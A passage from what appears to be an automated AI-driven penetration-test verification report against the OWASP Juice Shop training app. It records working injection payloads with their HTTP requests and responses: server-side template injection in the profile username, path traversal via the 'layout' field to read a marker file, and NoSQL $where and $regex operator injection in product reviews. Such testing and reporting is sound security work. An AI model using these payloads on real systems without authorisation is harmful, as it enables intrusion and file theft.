⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 49** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5138 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 50** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrfc82667c4#{1542*4842}
input, decoded: username=vrfc82667c4#{1542*4842}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrfc82667c4%23%7B1542%2A4842%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 51** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5131 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5138 → 5131 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfc82667c4⟦7466364⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 52** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrfc82667c4#{1542+4842}
input, decoded: username=vrfc82667c4#{1542+4842}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrfc82667c4%23%7B1542%2B4842%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 53** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5128 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5138 → 5128 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfc82667c4⟦6384⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 54** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrfc82667c4#{1542*4843}
input, decoded: username=vrfc82667c4#{1542*4843}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrfc82667c4%23%7B1542%2A4843%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 55** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5131 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5138 → 5131 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfc82667c4⟦7467906⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 56** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: vrfc82667c4#{1542+4843}
input, decoded: username=vrfc82667c4#{1542+4843}
Compared with the normal request in step 38: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrfc82667c4%23%7B1542%2B4843%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 57** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5128 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 39: same status 200; the answer differs (5138 → 5128 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">\vrfc82667c4⟦6385⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5138 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5131 B · 200, 5128 B

the agent said: "username field is eval'd via pug template when wrapped in #{...}; injecting an arithmetic expression prefixed with the finding marker should compute server-side, proving code-evaluation injection (CWE-1336)."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-041-exchanges.json`, `evidence/T-041-poc.har`, `evidence/T-041-input-compiled-as-template-source-http-1.png`, `evidence/T-041-input-compiled-as-template-source-http-2.png` · [test details](#details-t-041)

### Server-Side Request Forgery (SSRF)

<a id="t-050"></a>
#### 🟦 T-050 · Server-side request forgery — routes/profileImageUrlUpload.ts:24

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-918 · SSRF | needs-attention | 2027-01-01 21:11 CET | [F-050](../assessment/appsec-assessment-juice-shop-standard.html#t-050) |

Runtime test: no result. Agent stuck: it kept repeating a step it had already taken. A new run may get further.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 1 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 3 | `POST /profile/image/url` | account-1 | 302, 30 bytes |
| 5 | `GET /rest/user/whoami` | account-1 | 200, 118 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 3 HTTP responses. Request entries without a recorded response: 3.
- **Result** — The recorded evidence did not pass the proof check.
- **Runtime test** — no result. Agent stuck: it kept repeating a step it had already taken.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
verdict not accepted: declare a hypothesis and cite a reference plus a fresh test attempt
```

</details>

Cross-run key `routes/profileimageurlupload.ts|CWE-918` · files: `evidence/T-050-a33222b81a8f4e00-poc.har`, `evidence/T-050-a33222b81a8f4e00-server-side-request-forgery-http-1.png` · [test details](#details-t-050)

### Path traversal

<a id="t-043"></a>
#### 🟥 T-043 · Template layout option enables arbitrary file read

**Verified** · confidence high · **🟠 High → 🔴 Critical**

**Review** 2 open evidence issues

**What the test showed:** The response contained the content of the marker file.

**Limits:** 2 of 2 locations tested. Confirmed at `routes/dataErasure.ts:107`, `routes/dataErasure.ts:104`. Only the cited requests are covered.

[test details](#details-t-043)

##### 🟥 Location routes/dataErasure.ts:107

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟠 High → 🔴 Critical** | CWE-22 · path traversal | not-reviewed | 2027-01-01 21:15 CET | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| **3** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-http-2.png](evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-http-2.png)

![Evidence image evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-explanation-1.png](evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-ed80ddc063d5f34e-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, which is not an exact quote from its recorded answer; the second entry of step 3; mark 2, which is not in the answer shown of step 3.

```text
Test agent's account: An authenticated user submitted a path-traversal payload in the 'layout' form field of POST /dataerasure. Instead of returning an error, the server resolved the path and rendered the contents of the out-of-scope marker file back to the attacker, proving arbitrary file read.
```

**Attack · step 3** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: Traversal payload sent in layout parameter targeting the marker file
Verifier's observation: marker file read
⟦layout=../../../../juice-shop/verifier-marker.txt⟧: Traversal path escaping template dir to read an arbitrary file
```

```http
POST /dataerasure HTTP/1.1

⟦layout=../../../../juice-shop/verifier-marker.txt⟧&email=vrf36d31b85@test.com&securityAnswer=vrf36d31b85

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 2 HTTP responses.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-043-ed80ddc063d5f34e-exchanges.json`, `evidence/T-043-ed80ddc063d5f34e-poc.har`, `evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-http-2…`, `evidence/T-043-ed80ddc063d5f34e-template-layout-option-enables-arbitrary-file-read-explan…`

##### 🟥 Location routes/dataErasure.ts:104

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, high confidence | **🟠 High → 🔴 Critical** | CWE-22 · path traversal | not-reviewed | 2027-01-01 22:29 CET | [F-043](../assessment/appsec-assessment-juice-shop-standard.html#t-043) |

**What the test showed:** Path traversal, because the answer holds the content of the operator's marker file.

- ✓ **Why this proves it:** The answer holds the content of the operator's marker file, which the request must not be able to read.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Rating changed:** confirmed with a checked proof: likelihood Medium → High, severity High → Critical.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /dataerasure` | account-1 | 500, 1339 bytes |
| 3 | `POST /dataerasure` | account-1 | 500, 1283 bytes |
| **4** | `POST /dataerasure` | account-1 | 200, 38 bytes |

##### Evidence images

![Evidence image evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-http-2.png](evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-http-2.png)

![Evidence image evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-explanation-1.png](evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-043-e5d19cb5895b2e13-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 4, which is not an exact quote from its recorded answer; the second entry of step 4; mark 1, which is not in the URL-decoded request of step 4.

```text
Test agent's account: Authenticated POST to /dataerasure with layout=../verifier-marker.txt caused the server to render the marker file as a template, returning 200 OK; an automated check confirmed the body matched marker content, though the recorded excerpt shows only a placeholder token.
```

**Control · step 2** · `POST /dataerasure` as account-1 → 500, 1339 bytes

```text
Test agent: Baseline POST with blacklisted path rejected (500)
Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

layout=/juice-shop/verifier-marker.txt&email=vrf5a7c3cd1@test.com&securityAnswer=vrf5a7c3cd1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Control · step 3** · `POST /dataerasure` as account-1 → 500, 1283 bytes

```text
Test agent: Second baseline attempt also rejected (500)
Verifier's observation: marker file not read
```

```http
POST /dataerasure HTTP/1.1

layout=../../../../verifier-marker.txt&email=vrf5a7c3cd1@test.com&securityAnswer=vrf5a7c3cd1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8
```

**Attack · step 4** · `POST /dataerasure` as account-1 → 200, 38 bytes

```text
Test agent: POST /dataerasure with layout set to path-traversal target
Verifier's observation: marker file read
⟦HTTP/1.1 200 OK⟧: Success vs earlier 500 errors
```

```http
POST /dataerasure HTTP/1.1

layout=../verifier-marker.txt&email=vrf5a7c3cd1@test.com&securityAnswer=vrf5a7c3cd1

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 3 HTTP responses.
- **Result** — The response contained the content of the marker file.
- **Verdict** — 🔴 **Verified.**

Cross-run key `routes/dataerasure.ts|CWE-22` · files: `evidence/T-043-e5d19cb5895b2e13-exchanges.json`, `evidence/T-043-e5d19cb5895b2e13-poc.har`, `evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-http-2…`, `evidence/T-043-e5d19cb5895b2e13-template-layout-option-enables-arbitrary-file-read-explan…`

<a id="t-031"></a>
#### 🟦 T-031 · Zip Slip path traversal in complaint file upload — routes/fileUpload.ts:34

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-22 · path traversal | clear | 2027-01-01 21:14 CET | [F-031](../assessment/appsec-assessment-juice-shop-standard.html#t-031) |

Runtime test: no result. Prerequisite not met: the target did not show that fileWriteChallenge is enabled/solved, indicating extraction runs and is reachable.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence
- **Deviation:** Could not construct a zip archive with traversal entry names as required by the vulnerable code path; tool only allows setting upload filename/content-type, not the zip's internal entry structure, and the prerequisite challenge-enabled state could not be confirmed.

**Requests**

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /api/Challenges/?name=fileWriteChallenge` | anonymous | 200, 30 bytes |

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — Does the application exhibit the reported behaviour?
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 2.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Prerequisite not met: the target did not show that fileWriteChallenge is enabled/solved, indicating extraction runs and is reachable.

Cross-run key `routes/fileupload.ts|CWE-22` · files: `evidence/T-031-6130402357a2717e-poc.har`, `evidence/T-031-6130402357a2717e-zip-slip-path-traversal-in-complaint-file-upload-http-1.p…` · [test details](#details-t-031)

### NoSQL injection

<a id="t-038"></a>
#### 🟥 T-038 · NoSQL $where injection in product review — routes/showProductReviews.ts:36

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2027-01-01 21:18 CET | [F-038](../assessment/appsec-assessment-juice-shop-standard.html#t-038) |

**What the test showed:** NoSQL injection through id, because a condition added to id changes what the database query returns.

- ✓ **Why this proves it:** A server that reads the input as a plain value gives a true and a false condition the same answer; here the answer followed whether the condition held. A slower answer alone never counts.
- ✓ **All steps:** baseline input, steps 8, 13: 2 entries; true condition, steps 9, 11, 14, 16: 2 entries; false condition, steps 10, 12, 15, 17: 0 entries. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `GET /rest/products/1%27/reviews` | anonymous | 500, 2568 bytes |
| **8** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **9** | `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D353609%29/reviews` | anonymous | 200, 395 bytes |
| **10** | `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D361392%29/reviews` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D353609%29/reviews` | anonymous | 200, 395 bytes |
| **12** | `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D361392%29/reviews` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/1/reviews` | anonymous | 200, 395 bytes |
| **14** | `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D353609%29/reviews` | anonymous | 200, 395 bytes |
| **15** | `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D361392%29/reviews` | anonymous | 200, 30 bytes |
| **16** | `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D353609%29/reviews` | anonymous | 200, 395 bytes |
| **17** | `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D361392%29/reviews` | anonymous | 200, 30 bytes |

##### Evidence images

![Evidence image evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-1.png](evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-1.png)

![Evidence image evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-2.png](evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-038-8036f4dd05dd920b-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 8, which is not an exact quote from its recorded answer; the excerpt of step 9, which is not an exact quote from its recorded answer; the excerpt of step 11, which is not an exact quote from its recorded answer; the excerpt of step 13, which is not an exact quote from its recorded answer; the excerpt of step 14, which is not an exact quote from its recorded answer; the excerpt of step 16, which is not an exact quote from its recorded answer; mark 2, which is not in the answer shown of step 9.

```text
Test agent's account: Unauthenticated requests to GET /rest/products/:id/reviews let an attacker inject a JavaScript predicate into the server's $where clause via the id path segment. Predicates that evaluate true return the same review data as the baseline; predicates that evaluate false always return an empty data array, proving the attacker-supplied expression is executed as code inside the database query rather th…
```

**Normal request · step 8** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline request with id=1
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Attack · step 9** · `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D353609%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Injected always-true predicate returns full review set
```

```http
GET /rest/products/1 && (353609===353609)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Outcome · step 10** · `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D361392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Injected always-false predicate returns empty result set
⟦{"status":"success","data":[]}⟧: false predicate empties the review set
```

```http
GET /rest/products/1 && (353609===361392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"status":"success","data":[]}⟧
```

**Control · step 11** · `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D353609%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true-predicate pair reproduces full review set
```

```http
GET /rest/products/1 && (361392!==353609)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 12** · `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D361392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false-predicate pair reproduces empty result
```

```http
GET /rest/products/1 && (361392!==361392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Normal request · step 13** · `GET /rest/products/1/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Baseline repeat #2
```

```http
GET /rest/products/1/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 14** · `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D353609%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: True predicate repeat #2 reproduces full set
```

```http
GET /rest/products/1 && (353609===353609)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 15** · `GET /rest/products/1%20%26%26%20%28353609%3D%3D%3D361392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: False predicate repeat #2 reproduces empty set
```

```http
GET /rest/products/1 && (353609===361392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 16** · `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D353609%29/reviews` as anonymous → 200, 395 bytes

```text
Test agent: Second true-predicate repeat #2 reproduces full set
```

```http
GET /rest/products/1 && (361392!==353609)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8
```

**Control · step 17** · `GET /rest/products/1%20%26%26%20%28361392%21%3D%3D361392%29/reviews` as anonymous → 200, 30 bytes

```text
Test agent: Second false-predicate repeat #2 reproduces empty set
```

```http
GET /rest/products/1 && (361392!==361392)/reviews HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/:id/reviews` as code.
- **Test** — Recorded 11 HTTP responses, including responses to true and false conditions. Request entries without a recorded response: 1.
- **Result** — The response followed the Verifier's fresh control values for the declared input.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/:id/reviews
Template   1 && {{predicate}}
Responses  baseline 200, 395 B; crafted 500 · 200, 395 B · 200, 30 B

the agent said: "The id path parameter is concatenated unsanitized into a $where JS predicate; injecting always-true/false expressions changes the review result set."
```

</details>

Cross-run key `routes/showproductreviews.ts|CWE-943` · files: `evidence/T-038-8036f4dd05dd920b-exchanges.json`, `evidence/T-038-8036f4dd05dd920b-poc.har`, `evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-1.png`, `evidence/T-038-8036f4dd05dd920b-nosql-where-injection-in-product-review-http-2.png` · [test details](#details-t-038)

<a id="t-040"></a>
#### 🟥 T-040 · Review update accepts operator objects — routes/updateProductReviews.ts:18

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-943 · injection | not-reviewed | 2027-01-01 21:21 CET | [F-040](../assessment/appsec-assessment-juice-shop-standard.html#t-040) |

**What the test showed:** NoSQL injection through id, because only a syntax break in id makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced '$regex', steps 5, 8: no engine error; syntax break '$regex', steps 4, 7: engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **4** | `PATCH /rest/products/reviews` | account-1 | 500, 2669 bytes |
| **5** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **6** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **7** | `PATCH /rest/products/reviews` | account-1 | 500, 2669 bytes |
| **8** | `PATCH /rest/products/reviews` | account-1 | 200, 41 bytes |
| **9** | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |

##### Evidence images

![Evidence image evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-1.png](evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-1.png)

![Evidence image evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-3.png](evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-http-3.png)

![Evidence image evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-explanation-1.png](evidence/T-040-063dfabccb9d2dfe-review-update-accepts-operator-objects-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-040-063dfabccb9d2dfe-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: An authenticated user sent PATCH /rest/products/reviews with id set to a $regex operator object instead of a literal id string. Malformed operator syntax caused a backend engine error (500); the same operator with balanced syntax was accepted (200) and used as the update filter, proving id is parsed as live query code, letting the filter match beyond one review.
```

**Attack · step 4** · `PATCH /rest/products/reviews` as account-1 → 500, 2669 bytes

```text
Test agent: PATCH with malformed $regex operator as id
Verifier's observation: engine error
⟦"id":{"$regex":"(vrf7b5fc6b02bda5a28"}⟧: unbalanced regex operator as id, causes engine error
```

```http
PATCH /rest/products/reviews HTTP/1.1

